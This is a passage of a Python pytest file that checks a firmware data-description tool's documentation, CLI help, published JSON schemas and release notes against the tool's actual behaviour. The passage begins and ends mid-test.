        text, now, before = self.PHRASES[page]
        said = flattened(text)
        assert now in said, f"{page} no longer says: {now!r}"
        for stale in before:
            assert stale not in said, f"{page} still says: {stale!r}"


class TestWhatAConstantsRenameRewrites:
    """10:I10. A constant's rename rewrites every ``condition`` spelling it as a word, that word
    alone, beside its entry and its shapes: ``#if`` reads a name nothing defines as 0, and a
    condition left spelling the old name compiled its object out with every check clean. Each page
    that says what a constant's rename rewrites says so."""

    PHRASES: ClassVar[dict[str, tuple[str, str, str]]] = {
        "SPEC.md": (
            SPEC,
            "the declaration and every reference, `typename`, dimension or axis `size` spelling "
            "it, and, of every `condition` spelling a constant as a word, that word - refused up "
            "front",
            "dimension or axis `size` spelling it - refused up front",
        ),
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            "a declared constant from its entry or from any dimension or axis ``size`` spelling "
            "it, in its entry, in every one of those and in every ``condition`` spelling it as a "
            "word, where that word alone is rewritten: ``#if`` reads a name nothing defines as 0, "
            "so a condition left spelling the old name would compile its object out with every "
            "check clean.",
            "a declared constant from its entry or from any dimension or axis ``size`` spelling "
            "it. For those three",
        ),
        "editors/vscode/README.md": (
            (ROOT / "editors" / "vscode" / "README.md").read_text(encoding="utf-8"),
            "and a declared type or constant across its declaration and every `typename`, "
            "dimension or `size` spelling it, and a constant across the word of every `condition` "
            "spelling it - in every project",
            "dimension or `size` spelling it - in every project",
        ),
    }
    """Each page, what it says now, and what it said before, of the shapes alone."""

    @pytest.mark.parametrize("page", sorted(PHRASES))
    def test_the_page_says_a_constant_s_rename_rewrites_its_word_in_a_condition(
        self, page: str
    ) -> None:
        text, now, before = self.PHRASES[page]
        said = flattened(text)
        assert now in said, f"{page} no longer says: {now!r}"
        assert before not in said, f"{page} still says: {before!r}"

    def test_the_editor_page_says_only_the_word_is_replaced_and_how_a_name_is_written(
        self,
    ) -> None:
        """10:I9 beside it: a raster's name may hold a quote or a backslash, which the rename
        wrote raw between the quotes, so that no file it rewrote parsed, or read back another
        name. The sentence saying how a rename writes says both."""
        said = flattened(EDITOR_INTEGRATION)
        assert (
            "Only the characters between the quotes are replaced - in a ``condition``, the "
            "constant's own word, never a longer identifier holding it - and the new name is "
            "written there as json spells it, escaping the quote or the backslash a raster's name "
            "may hold, so formatting survives and free text is left alone."
        ) in said
        assert (
            "Only the characters between the quotes are replaced, so formatting survives"
        ) not in said


class TestAnExternalTypeIsNotRenamed:
    """10:M9. An external type's name is the one the header that defines it spells, which no
    rename of a description reaches, so neither the editor's ``F2`` nor the page's Types tab
    renames one. Every page that says what a type's rename does, or what a rename refuses, says
    so."""

    PHRASES: ClassVar[dict[str, tuple[str, tuple[str, ...]]]] = {
        "SPEC.md": (
            SPEC,
            (
                "because a rename that silently merges two objects compiles, links, and shares "
                "storage nobody intended to share, and refused for an external type that a "
                "project it reaches declares, since its name is the one the header defining it "
                "spells and a rename of the descriptions would leave that header defining the old "
                "one; and quick fixes",
            ),
        ),
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            (
                "which the loader would refuse. An external type is not renamed at all, from its "
                "entry or from any ``typename``: its name is the one the header defining it "
                "spells, which no edit of a description reaches, so a rename would leave that "
                "header defining the old name and stop the build at its first compile. It is "
                "refused, naming the header, wherever a project the rename reaches declares the "
                "type so.",
            ),
        ),
        "editors/vscode/README.md": (
            (ROOT / "editors" / "vscode" / "README.md").read_text(encoding="utf-8"),
            (
                "when that is not yours. An external type is not renamed at all, its name being "
                "the one the header defining it spells, and that refusal names the image too",
            ),
        ),
        "docs/gui.rst": (
            GUI_GUIDE,
            (
                "what a scalar type fixes is changed there, and renaming a type rewrites every "
                "declaration and member naming it in one edit, but an external type is refused, "
                "its name being the one the header defining it spells.",
            ),
        ),
        "docs/developer_documentation.rst": (
            PAGES["docs/developer_documentation.rst"],
            (
                "``ddd.lsp.navigation.Index`` records every type's entry and the header of each "
                "external one, every declaration and member naming one,",
                "A rename is the editor's rename - ``rename_sites`` says which strings it "
                "rewrites, ``named_by_a_header`` why an external type is not renamed at all and "
                "``rename_problem`` why a name may not be used, so the tab and the editor cannot "
                "disagree -",
            ),
        ),
    }

    @pytest.mark.parametrize("page", sorted(PHRASES))
    def test_the_page_says_an_external_type_is_not_renamed(self, page: str) -> None:
        text, phrases = self.PHRASES[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"

    def test_no_page_still_says_every_type_is_renamed(self) -> None:
        """The Types tab was said to rename a type with every name reaching it, and the module
        notes named the one check of a new name alone."""
        for page, stale in (
            (
                GUI_GUIDE,
                "and renaming one rewrites every declaration and member naming it in one edit.",
            ),
            (
                PAGES["docs/developer_documentation.rst"],
                "says which strings it rewrites and ``rename_problem`` why a name may not be used",
            ),
        ):
            assert stale not in flattened(page)


class TestWhatTheSharedTabCountsAsAUse:
    """14:M13 and 10:I10 on the page. The Shared files tab renames a constant through the
    editor's sites, and counts, lists and refuses a removal by a constant's uses: its shapes and
    the conditions spelling it, a constant only a condition spells having read as used by nothing
    and gone. The guide to ``ddd gui`` says so."""

    def test_the_page_says_a_rename_rewrites_the_word_of_a_condition(self) -> None:
        assert (
            "Renaming one rewrites every place naming it in one edit - for a constant every shape "
            "spelling it and its word in every ``condition`` spelling it; for a section"
        ) in flattened(GUI_GUIDE)

    def test_the_page_says_a_condition_spelling_a_constant_refuses_its_removal(self) -> None:
        said = flattened(GUI_GUIDE)
        assert (
            "Removing one is refused while anything still names it - a shape or a ``condition`` "
            "spelling it, for a constant; a definition placing data there, for a section;"
        ) in said
        assert "still names it - a shape, for a constant;" not in said


class TestWhatThePolicySaysOfAnAdvisory:
    """20:I4. ``SECURITY.md`` said which release is supported and how to report a vulnerability
    privately, and nothing of an advisory: which versions one names, or where one is published.
    Two sentences of its *Supported versions* say so now, and these tests hold them."""

    POLICY: ClassVar[str] = flattened((ROOT / "SECURITY.md").read_text(encoding="utf-8"))
    """``SECURITY.md``, its line breaks flattened."""

    def test_an_advisory_names_the_versions_it_covers_supported_or_not(self) -> None:
        """Only the latest release is supported, and an advisory may cover older ones too."""
        assert "An advisory names the versions it covers, supported or not." in self.POLICY

    def test_one_appears_on_the_security_tab_and_in_the_release_that_fixes_it(self) -> None:
        assert (
            "Advisories appear on this repository's **Security** tab, as GitHub security "
            "advisories, and, for a release that fixes one, in that release's entries in "
            "[the changelog](CHANGELOG.md)."
        ) in self.POLICY


class TestRunningFromTheSources:
    """20:M2. The getting started page lets a reader run the tool out of a checkout
    without installing it, and the page said that every command it shows works so. Without the
    runtime dependencies the version and the help still answer, and so does ``cmake-dir``, while
    ``check`` ended in a traceback, ``No module named 'pydantic'``, as ``list``, ``checks``,
    ``templates-dir`` and ``schema`` do. The page now says what is installed first, and these
    tests hold what it says of the tool without it to the tool."""

    @staticmethod
    def from_the_sources(*arguments: str) -> subprocess.CompletedProcess[str]:
        """``PYTHONPATH=src python -m ddd`` in this checkout, run by an interpreter that sees no
        installed package: ``-S`` leaves the site directories off its path, and every runtime
        dependency with them, as an environment holding nothing would."""
        return subprocess.run(
            [sys.executable, "-S", "-m", "ddd", *arguments],
            cwd=ROOT,
            env={**os.environ, "PYTHONPATH": str(ROOT / "src")},
            capture_output=True,
            text=True,
            check=False,
        )

    def test_the_interpreter_they_run_under_sees_no_dependency(self) -> None:
        """The control under the two below: an interpreter that reached pydantic would have them
        weigh nothing."""
        ran = subprocess.run(
            [sys.executable, "-S", "-c", "import pydantic"],
            capture_output=True,
            text=True,
            check=False,
        )
        assert ran.returncode != 0, "pydantic is importable without the site directories"
        assert "No module named 'pydantic'" in ran.stderr

    @pytest.mark.parametrize(
        ("arguments", "answer"),
        [(["--version"], f"ddd {__version__}\n"), (["--help"], "usage: ddd ")],
        ids=["the version", "the help"],
    )
    def test_without_its_dependencies_the_version_and_the_help_still_answer(
        self, arguments: list[str], answer: str
    ) -> None:
        ran = self.from_the_sources(*arguments)
        assert ran.returncode == 0, ran.stderr
        assert ran.stdout.startswith(answer), ran.stdout

    def test_without_them_check_fails_naming_pydantic(self) -> None:
        ran = self.from_the_sources("check", "examples/demo/demo.ddd.json")
        assert ran.returncode != 0, ran.stdout
        assert "No module named 'pydantic'" in ran.stderr

    def test_the_requirements_install_nothing_of_ddd(self) -> None:
        """What the start page has the reader install first: the runtime requirements alone, and
        nothing that installs the project from the checkout."""
        lines = [
            line.strip()
            for line in (ROOT / "requirements.txt").read_text(encoding="utf-8").splitlines()
            if line.strip() and not line.startswith("#")
        ]
        assert lines, "requirements.txt lists nothing"
        assert not [line for line in lines if line.startswith(("-e", ".", "ddd"))], lines

    def test_the_start_page_says_what_is_installed_first(self) -> None:
        """What runs from the sources once the dependencies are installed, what does not
        without them, and, on the getting started page, which they are."""
        started = flattened(PAGES["docs/getting_started.rst"])
        claims = {
            "the page, once": "once the runtime dependencies ``requirements.txt`` lists are "
            "installed - which installs nothing of DDD itself",
            "the page, the install": "$ pip install -r requirements.txt # pydantic, jinja2 and "
            "pyelftools",
            "the page, without them": "Without them, the version and the help still answer, and "
            "``check`` fails, naming the ``pydantic`` it cannot import.",
            "the page, with them": "With them, ``PYTHONPATH=src python -m ddd`` and ``ddd`` are "
            "the same program invoked in two ways",
            "the page, the dependencies": "its runtime dependencies are pydantic, which parses and "
            "validates the description files, jinja2, which renders the generated artefacts, and "
            "pyelftools, which reads a linked ELF image",
            "the page, all three": "All three are installed with it",
            "the page, offline": "the wheel carries everything DDD needs apart from those three",
        }
        missing = [what for what, claim in claims.items() if claim not in started]
        assert not missing, f"the page no longer says {missing}"
        assert "its only runtime dependencies" not in started
        installation = started.split("Installation ---", 1)[1].split(".. code-block::", 1)[0]
        for line in (ROOT / "requirements.txt").read_text(encoding="utf-8").splitlines():
            if line.strip() and not line.startswith("#"):
                name = re.split(r"[<>=!~ ]", line, maxsplit=1)[0]
                assert name in installation, f"the getting started page does not name {name}"


class TestCommandLineHelp:
    """The help strings become markup, so they have to be safe as markup."""

    def test_no_help_string_carries_markup_characters(self) -> None:
        """autoprogram inserts every help string into the reference page as rST.

        A lone asterisk opens an emphasis that never closes, a backtick opens an
        interpreted role, and a pipe opens a substitution: each is a build warning, and the
        documentation image builds with -W, so each fails the build. The text is prose meant
        for a terminal, so the rule is simply to keep those characters out of it.
        """
        offenders = []

        def walk(parser: argparse.ArgumentParser, prefix: str) -> None:
            for action in parser._actions:
                if action.help and re.search(r"[*`|]", action.help):
                    name = " ".join(action.option_strings) or action.dest
                    offenders.append(f"{prefix} {name}")
                if isinstance(action, argparse._SubParsersAction):
                    for command, sub in action.choices.items():
                        walk(sub, f"{prefix} {command}")

        walk(_build_parser(), "ddd")
        assert not offenders, (
            f"help text carrying reStructuredText inline markup: {offenders}. Rewrite it "
            f"without * ` or |, which the generated command line reference cannot escape."
        )


def record_section() -> str:
    """Section 3.6 of the specification, the build record's, and nothing of the others."""
    start = SPEC.index("### 3.6 Build record")
    return SPEC[start : SPEC.index("### 3.7 ", start)]


class TestTheRecordSaysWhereTheDescriptionCameFrom:
    """The build record's ``origin`` key, in every page that states what ``ddd gui`` does with a
    project whose record sits beside it."""

    def test_the_record_table_has_the_key_and_the_formats(self) -> None:
        rows = {
            line.split("`")[1]: line for line in record_section().splitlines() if "| `" in line[:3]
        }
        assert "description" not in rows
        assert (
            "present only for a project description given to the build as `PROJECT`"
            in (rows["origin"])
        )
        assert "`collected` is what `--origin` says for it" in rows["origin"]
        assert "`2` for a record with an `origin`" in rows["format"]
        assert "highest this version understands" in rows["format"]

    def test_the_specification_says_what_the_key_costs_and_whom(self) -> None:
        text = flattened(record_section())
        assert "The key is named `origin` and not `description`, which is a declaration's" in text
        assert "A record without the key is read as `collected`" in text
        assert "stays refused until the build is configured again" in text
        assert "A DDD from 0.11.0 on declines a record stamped past its format" in text
        assert "an older one skips it in silence" in text
        assert "so what this costs is a given description's record alone" in text
        assert "reads a record of format `1` and of format `2` alike" in text
        assert "reading it as `given` would open every build made before" in text

    def test_the_build_page_example_is_the_record_the_tool_writes(self, tmp_path: Path) -> None:
        page = PAGES["docs/build_integration.rst"]
        start = page.index(".. code-block:: json", page.index("What the build tells an editor"))
        example = json.loads(page[start:].split("\n\n", 2)[1])
        target = tmp_path / "ddd-build.json"
        arguments = ["build-info", str(ROOT / "examples/demo/demo.ddd.json"), "-o", str(target)]
        assert main([*arguments, "--image", "firmware.elf", "-W", "unused-output=info"]) == EXIT_OK
        written = json.loads(target.read_text(encoding="utf-8"))
        assert list(example) == list(written)
        assert (example["format"], example["image"], example["severity"]) == (
            written["format"],
            written["image"],
            written["severity"],
        )

    def test_the_build_page_says_what_the_key_costs_and_whom(self) -> None:
        text = flattened(PAGES["docs/build_integration.rst"])
        assert '``"origin": "given"`` and is stamped ``"format": 2``' in text
        assert "has no such key and keeps the shape of format 1" in text
        assert "a record without the key is read as collected" in text
        assert "stays refused until the build is configured again" in text
        assert "falls on ``PROJECT`` builds alone" in text
        assert (
            "a DDD from 0.11.0 on declines a record of format 2 as written by a newer DDD" in text
        )
        assert "an older one skips it in silence" in text

    def test_the_command_line_page_says_it(self) -> None:
        text = flattened(PAGES["docs/command_line_interface.rst"])
        assert "``--origin given``, written into the record, which is then format 2" in text
        assert "tells the two apart" not in text

    def test_the_guide_to_ddd_gui_says_it(self) -> None:
        """What ``ddd gui`` does with a description whose record says it was given to the
        build, and with one whose record does not, read on ``docs/gui.rst``."""
        text = flattened(GUI_GUIDE)
        assert 'is edited as any other where its record says so, ``"origin": "given"``' in text
        assert "Any other record beside a description makes it a generated one" in text
        assert "stays refused until the build is configured again" in text
        assert "tells the two apart" not in text

    def test_the_developer_page_says_it(self) -> None:
        text = flattened(PAGES["docs/developer_documentation.rst"])
        assert "What says a description is not generated is its record's ``origin`` key" in text
        assert "Any other record is the build's, a record without the key included" in text
        assert "stays refused until the build is configured again" in text
        assert "tells the two apart yet" not in text

    def test_the_help_of_the_command_says_it(self) -> None:
        said = ""
        for action in _build_parser()._actions:
            if isinstance(action, argparse._SubParsersAction):
                for action_of_command in action.choices["build-info"]._actions:
                    if "--origin" in action_of_command.option_strings:
                        said = action_of_command.help or ""
        assert "which stamps the record format 2 and which ddd gui then edits" in said
        assert "which ddd gui refuses to write into" in said

    def test_the_start_page_journey_stamps_its_record_one_past_the_format_read(self) -> None:
        """A journey that writes a record in a format too new for the start page to list it, and
        says what the page then prints: both follow ``BUILD_INFO_FORMAT``, so the next raise
        cannot leave the journey stamping a format this version reads."""
        from ddd.build_info import BUILD_INFO_FORMAT

        spec = (ROOT / "gui" / "e2e" / "start.spec.ts").read_text(encoding="utf-8")
        stamped = re.search(r'"build", \{ format: (\d+), project: join\(directory, "demo', spec)
        assert stamped is not None
        assert int(stamped.group(1)) == BUILD_INFO_FORMAT + 1
        assert (
            f"written in format {BUILD_INFO_FORMAT + 1} by a newer DDD, and this one understands "
            f"up to format {BUILD_INFO_FORMAT}"
        ) in spec


def published_kinds() -> list[str]:
    """The file formats ``ddd schema`` publishes, which is what these tests are about."""
    from ddd.cli import schema_models

    return sorted(schema_models())


def published(kind: str) -> dict[str, Any]:
    """One published schema, exactly as ``ddd schema`` writes it."""
    from ddd.cli import schema_text

    loaded: dict[str, Any] = json.loads(schema_text(kind))
    return loaded


def objects_in(schema: dict[str, Any]) -> list[tuple[str, dict[str, Any]]]:
    """Every object in a schema that has properties, named for a failure message."""
    return [("<root>", schema), *schema.get("$defs", {}).items()]


def descriptions_in(node: object) -> list[str]:
    """Every description anywhere in a schema, which is everything an editor will show."""
    if isinstance(node, dict):
        found = [node["description"]] if isinstance(node.get("description"), str) else []
        return found + [text for value in node.values() for text in descriptions_in(value)]
    if isinstance(node, list):
        return [text for value in node for text in descriptions_in(value)]
    return []


def python_names() -> set[str]:
    """Every public function and module constant of the package, by name.

    Not the classes: a model's name is often the name of the thing in the file format too -
    ``Enumerator``, ``Limits`` - and saying it is saying something a reader of the json can
    act on. A function or a constant never is.
    """
    found: set[str] = set()
    for path in (ROOT / "src" / "ddd").rglob("*.py"):
        for node in ast.parse(path.read_text(encoding="utf-8")).body:
            if isinstance(node, ast.FunctionDef):
                found.add(node.name)
            elif isinstance(node, ast.AnnAssign | ast.Assign):
                targets = [node.target] if isinstance(node, ast.AnnAssign) else node.targets
                found.update(
                    target.id
                    for target in targets
                    if isinstance(target, ast.Name) and target.id.isupper()
                )
    return {name for name in found if not name.startswith("_")}


def enumerations_in(node: object) -> list[dict[str, Any]]:
    """Every closed set of values in a schema, wherever it sits."""
    if isinstance(node, dict):
        found = [node] if isinstance(node.get("enum"), list) else []
        return found + [entry for value in node.values() for entry in enumerations_in(value)]
    if isinstance(node, list):
        return [entry for value in node for entry in enumerations_in(value)]
    return []


class TestPublishedSchemas:
    """The schemas are the editor integration, so what they carry is a promise.

    Everything here is checked against what ``ddd schema`` actually writes rather than against
    the models, because the file is what an editor reads and the two are only the same for as
    long as nothing between them drops anything.
    """

    def test_the_conversion_union_is_published_as_anyof_for_every_kind_it_has(self) -> None:
        """The generator recognises the conversion union by the kinds the union itself declares.

        A list written into the generator went stale the moment a fourth kind arrived: the
        equality failed, the union was published as ``oneOf``, and ``{}`` - which the loader
        reads as the identity - became invalid to an editor. Derived from the union, the set
        cannot lag behind it.
        """
        from ddd.models import Conversion
        from ddd.models.objects import discriminator_tags
        from ddd.models.schema import CONVERSION_KINDS

        # The set stays derived, and today's four kinds are a floor a derivation alone could
        # not hold: read from the same union, it would not notice a kind dropping out.
        assert discriminator_tags(Conversion) == CONVERSION_KINDS
        assert {"identity", "linear", "enum", "string"} <= CONVERSION_KINDS

        def unions(node: object) -> list[dict[str, object]]:
            """Every discriminated union in the published schema, wherever it sits."""
            found: list[dict[str, object]] = []
            if isinstance(node, dict):
                if "discriminator" in node:
                    found.append(node)
                found.extend(union for child in node.values() for union in unions(child))
            elif isinstance(node, list):
                found.extend(union for child in node for union in unions(child))
            return found

        conversions = [
            union
            for union in unions(published("component"))
            if set(union["discriminator"]["mapping"]) == CONVERSION_KINDS  # type: ignore[index]
        ]
        assert conversions, "the component schema publishes no conversion union"
        for union in conversions:
            assert "anyOf" in union and "oneOf" not in union
            assert len(union["anyOf"]) == len(CONVERSION_KINDS)  # type: ignore[arg-type]

    def test_the_file_roots_allow_the_editor_binding(self) -> None:
        """Every root, not a hand-kept list of them: a new file kind joins the guard by
        subclassing ``FileRoot``, instead of silently shipping without the ``$schema`` key."""
        from ddd.models.common import FileRoot

        roots = FileRoot.__subclasses__()
        # FileRoot's own docstring states this count in prose ("seven"); this assertion is
        # what keeps that stated count from rotting the way the count it replaced did.
        assert len(roots) == len(FILE_KINDS), f"expected every file root, found {roots}"
        for model in roots:
            schema = model.model_json_schema(by_alias=True)
            assert "$schema" in schema["properties"], f"{model.__name__} rejects $schema"

    @pytest.mark.parametrize("kind", published_kinds())
    def test_every_schema_states_the_dialect_it_is_written_in(self, kind: str) -> None:
        """A contract that does not say which dialect it speaks leaves a validator guessing."""
        assert published(kind)["$schema"] == "https://json-schema.org/draft/2020-12/schema"

    @pytest.mark.parametrize("kind", published_kinds())
    def test_every_schema_is_titled_for_the_person_reading_it(self, kind: str) -> None:
        """The title heads the hover, so it names the file format rather than a python class."""
        title = published(kind)["title"]
        assert title.startswith("DDD "), f"{kind} is titled {title!r}"

    @pytest.mark.parametrize("kind", published_kinds())
    def test_every_authored_field_carries_hover_documentation(self, kind: str) -> None:
        """A field without a description is a blank tooltip in every editor.

        Nothing is exempt. ``kind`` used to be, on the reading that a fixed tag has nothing
        behind it, and the four conversion tags were the only blank hovers in all eight
        published schemas - on the one key a reader typing ``"kind": "linear"`` is looking at.
        """
        undocumented = [
            f"{name}.{field}"
            for name, definition in objects_in(published(kind))
            for field, spec in definition.get("properties", {}).items()
            if "description" not in spec
        ]
        assert not undocumented, (
            f"fields with a blank editor tooltip: {undocumented}. Add an attribute "
            f"docstring; use_attribute_docstrings carries it into the schema."
        )

    @pytest.mark.parametrize("kind", published_kinds())
    def test_every_enumerated_value_says_what_it_means(self, kind: str) -> None:
        """A closed set of values is where hover documentation is worth the most.

        Which datatype to pick, or what a curve is as against a value block, is exactly the
        question an author has while typing - and the answer is already written under the
        member of the enum, so failing to carry it here throws away documentation that exists.
        """
        for enumeration in enumerations_in(published(kind)):
            values = enumeration["enum"]
            documented = enumeration.get("enumDescriptions")
            assert documented is not None, f"{values} is published with no per-value docs"
            assert len(documented) == len(values), f"{values} and its docs are not parallel"
            assert all(documented), f"{values} has a blank entry: {documented}"
            for value, text in zip(values, documented, strict=True):
                assert f"``{value}`` - {text}" in enumeration["description"], (
                    f"the description of {values} does not spell out {value!r}; the two "
                    f"spellings of the value documentation have come apart"
                )

    def test_every_kind_of_data_object_documents_its_own_tag(self) -> None:
        """``kind`` decides the shape of the whole definition, so it is the worst blank hover."""
        from ddd.models import ObjectKind

        schema = published("component")
        tagged = {
            definition["properties"]["kind"]["const"]: definition["properties"]["kind"]
            for definition in schema["$defs"].values()
            if "const" in definition.get("properties", {}).get("kind", {})
        }
        for object_kind in ObjectKind:
            assert object_kind.value in tagged, f"{object_kind.value} is not a variant"
            assert tagged[object_kind.value].get("description"), (
                f"'kind': '{object_kind.value}' hovers blank"
            )

    @pytest.mark.parametrize("kind", published_kinds())
    def test_no_description_reaches_an_editor_as_markup_it_cannot_render(self, kind: str) -> None:
        """The docstrings are written as rST for the api documentation; a schema shows markdown.

        An interpreted role left in place arrives as the literal characters ``:class:`Foo```,
        which is noise at best and, since it names something in the python sources, points a
        reader at code they do not have.
        """
        offenders = [
            text for text in descriptions_in(published(kind)) if re.search(r":\w+:`", text)
        ]
        assert not offenders, f"reStructuredText roles left in {kind}: {offenders}"

    @pytest.mark.parametrize("kind", published_kinds())
    def test_no_description_sends_the_reader_into_the_python_sources(self, kind: str) -> None:
        """Whoever reads these writes json; a dotted module path is an answer to nobody."""
        offenders = [text for text in descriptions_in(published(kind)) if "ddd.models" in text]
        assert not offenders, f"{kind} refers the reader to python: {offenders}"

    @pytest.mark.parametrize("kind", published_kinds())
    def test_no_description_names_a_python_object_of_this_package(self, kind: str) -> None:
        """The same rule as above, asked of the names rather than of the module paths.

        These strings are what an editor hovers and what ``ddd schema`` publishes, and a
        reader of them has the json in front of them and nothing else: "see ``resolve_export``"
        and "that is what ``DICTIONARY_FORMAT`` exists to make safe" point at code they do not
        have, and ``None`` is a value the document spells ``null``.
        """
        quoted = {
            name
            for text in descriptions_in(published(kind))
            for name in re.findall(r"``([A-Za-z_][A-Za-z_0-9]*)``", text)
        }
        offenders = sorted(quoted & (python_names() | {"None"}))
        assert not offenders, (
            f"{kind} hovers the names of python objects: {offenders}. Say the rule, or point "
            f"at the page that states it; write ``null`` for the json value."
        )


class TestTheShorthandsThePagesRecommend:
    """What the loader accepts, the published schema has to accept as well.

    The pages recommend ``"conversion": {}``, the mapping form of the enumerators and a bare
    unit spelling, and tell the reader to bind an editor to the schema; a schema that refused
    them underlined every recommended spelling in red while ``ddd check`` passed the file.
    """

    @staticmethod
    def accepted(kind: str, document: dict[str, Any]) -> None:
        jsonschema.validate(document, published(kind))

    def test_an_empty_conversion_is_the_identity(self) -> None:
        self.accepted(
            "component",
            {
                "component": {
                    "name": "Sensor",
                    "interface": [
                        {
                            "scope": "output",
                            "definition": {
                                "name": "Raw",
                                "kind": "measurement",
                                "datatype": "uint16",
                                "conversion": {},
                                "volatile": False,
                            },
                        }
                    ],
                }
            },
        )

    def test_enumerators_may_be_written_as_a_mapping(self) -> None:
        self.accepted(
            "component",
            {
                "component": {
                    "name": "Sensor",
                    "interface": [
                        {
                            "scope": "output",
                            "definition": {
                                "name": "Mode",
                                "kind": "measurement",
                                "datatype": "uint8",
                                "conversion": {
                                    "kind": "enum",
                                    "name": "Mode_t",
                                    "enumerators": {"MODE_OFF": 0, "MODE_RUN": 1},
                                },
                                "volatile": False,
                            },
                        }
                    ],
                }
            },
        )

    def test_a_unit_may_be_a_bare_spelling(self) -> None:
        self.accepted("units", {"units": ["Nm", "rpm", {"unit": "degC", "description": "x"}]})


class TestWhatTheLoaderRefusesTheSchemaRefusesAsWell:
    """The published schema is the first reader of a description file, so it has to agree.

    A schema that accepts what ``ddd check`` then refuses is the worse of the two answers: the
    editor says the file is fine while the build says it is not, and the author is told about
    the mistake by whoever runs the pipeline. A declared type named after a base datatype is
    the case that went unnoticed, because the published pattern carried the eleven spellings
    exactly while the loader compares them without regard to case.
    """

    @staticmethod
    def refused(kind: str, model: type[BaseModel], document: dict[str, Any]) -> None:
        with pytest.raises(ValidationError):
            model.model_validate(document)
        with pytest.raises(jsonschema.ValidationError):
            jsonschema.validate(document, published(kind))

    @pytest.mark.parametrize("name", ["uint16", "UINT16", "Uint16", "BOOLEAN", "Float64"])
    def test_a_declared_type_may_not_spell_a_base_datatype_in_any_case(self, name: str) -> None:
        from ddd.models import TypesFile

        self.refused(
            "types",
            TypesFile,
            {"types": [{"type": "scalar", "name": name, "datatype": "uint16", "conversion": {}}]},
        )

    @pytest.mark.parametrize(
        "enumerators", [{"A": 18446744073709551616}, {"1bad": 0}, {"A": 0, "no-dash": 1}]
    )
    def test_the_mapping_form_of_enumerators_publishes_its_own_rules(
        self, enumerators: dict[str, int]
    ) -> None:
        """The list form publishes the value bound and the name pattern; the shorthand did
        not, so an editor bound to the schema accepted what ``ddd check`` then refused."""
        from ddd.models import ComponentFile

        self.refused(
            "component",
            ComponentFile,
            {
                "component": {
                    "name": "Sensor",
                    "interface": [
                        {
                            "scope": "output",
                            "definition": {
                                "name": "Mode",
                                "kind": "measurement",
                                "datatype": "uint8",
                                "conversion": {
                                    "kind": "enum",
                                    "name": "Mode_t",
                                    "enumerators": enumerators,
                                },
                                "volatile": False,
                            },
                        }
                    ],
                }
            },
        )

    @pytest.mark.parametrize("name", ["uint16", "UINT16", "Uint16"])
    def test_a_typename_may_not_spell_a_base_datatype_in_any_case(self, name: str) -> None:
        from ddd.models import ComponentFile

        self.refused(
            "component",
            ComponentFile,
            {
                "component": {
                    "name": "Sensor",
                    "interface": [
                        {
                            "scope": "output",
                            "definition": {
                                "name": "Speed",
                                "kind": "measurement",
                                "typename": name,
                                "volatile": False,
                            },
                        }
                    ],
                }
            },
        )


def json_blocks(page: str) -> list[Any]:
    """Every json code block of a page that parses, as the value it holds."""
    found: list[Any] = []
    for match in re.finditer(r"\.\. code-block:: json\n\n((?:   .*\n|\n)+)", PAGES[page]):
        text = "\n".join(line[3:] for line in match.group(1).splitlines())
        try:
            found.append(json.loads(text))
        except json.JSONDecodeError:
            continue  # a fragment, shown for one key
    return found


def without_descriptions(node: Any) -> Any:
    """A schema with its documentation elided, which is how the page shows one.

    Only the prose goes: a property that happens to be called ``description`` stays.
    """
    if isinstance(node, dict):
        return {
            key: without_descriptions(value)
            for key, value in node.items()
            if not (key == "description" and isinstance(value, str))
        }
    if isinstance(node, list):
        return [without_descriptions(value) for value in node]
    return node


UNRELEASED = CHANGELOG.split("\n## ", 2)[1].split("\n", 1)[1]
"""The topmost release note, which is the one describing the tree as it stands.

While a release is being prepared that section is ``## Unreleased``; the moment it is cut the
same section carries its number and still describes this tree, until the next change puts an
``## Unreleased`` above it - which this follows on its own. An older entry describes the tree
as it stood and is held to nothing; a count or a format number that goes stale while eight
branches write into one section goes stale here.
"""

REVIEW_PHRASE = "a review of the whole tool"
"""How an entry that closes a finding of the 2026-09-15 review says where it comes from."""


class TestBranch13sEntriesSayOnlyWhatHolds:
    """17:M2, 6:M5, 6:M3, 6:M4, 7:M8, 1:M3, 7:M10 and 18:M8: six sentences of the release note
    say what the tree does, and of ``ddd gui`` what it does and what its reader sees today,
    never the trigger of a weakness or its measurement."""

    @pytest.mark.parametrize(
        "claim",
        [
            "A key spelled twice, `NaN`, `Infinity`, `-Infinity` and a number no double holds, "
            "`1e-400`, are still `json-syntax`, and the finding now carries the pointer of the key "
            "or the value,",
            "text that is no json, two byte order marks among it, keeps its line and column.",
            "and left the file unpublished in `ddd lsp`; it is the `schema` finding of the unknown "
            "key, exit 1, which `ddd gui` lists among the project's findings as it lists any "
            "other,",
            "`ddd gui` has no dictionary for such a project, which does not load.",
            "a limit moved by between 1e-11 and 1e-9 of its end is newly reported by "
            "`narrowed-limits`, `narrowed-read-limits` and `widened-limits`",
            "and the page's new component named `errno` is newly refused, as reserved.",
            "every `local` declaration is asked now, and the reference is reported in both orders, "
            "its note at the first local, in load order, of a component other than the one "
            "referring.",
        ],
        ids=[
            "the-reader's-refusals",
            "two-byte-order-marks",
            "a-long-bracketed-key",
            "a-block-refused",
            "a-limit-moved",
            "a-component-named-errno",
            "two-locals",
        ],
    )
    def test_the_entry_says_what_holds(self, claim: str) -> None:
        assert claim in flattened(UNRELEASED)

    @pytest.mark.parametrize(
        "said",
        [
            "a number no double holds and two byte order marks",
            "a limit narrowed by between 1e-11",
            "where it was refused as a C header's name",
            "the project reports the same in both orders",
        ],
    )
    def test_the_entry_no_longer_says(self, said: str) -> None:
        assert said not in flattened(UNRELEASED)


class TestTheReleaseNote:
    """The unreleased entries are held to the tree they describe.

    A note is held to every claim it makes rather than required to make it: the note after a
    release starts with whatever its first change says.
    """

    def test_the_respelling_names_what_migrating_costs_for_a_boolean_too(self) -> None:
        """A description may spell a boolean ``1`` or ``0``, and a cell typed, or a table pasted,
        over such a value respells it, as it does a float array's whole numbers."""
        text = flattened(UNRELEASED)
        assert (
            "Migrating costs a diff: a table pasted over a float array whose file spells whole "
            "numbers, or spells a `float32` at double precision, rewrites that spelling, and so "
            "does a cell typed, or a table pasted, over a boolean the file spells `1` or `0`, "
            "which is rewritten `true` or `false`; the diff shows it. The values mean the same."
        ) in text

    def test_the_changelog_names_both_identifiers_of_a_name_asked_for_twice(self) -> None:
        assert (
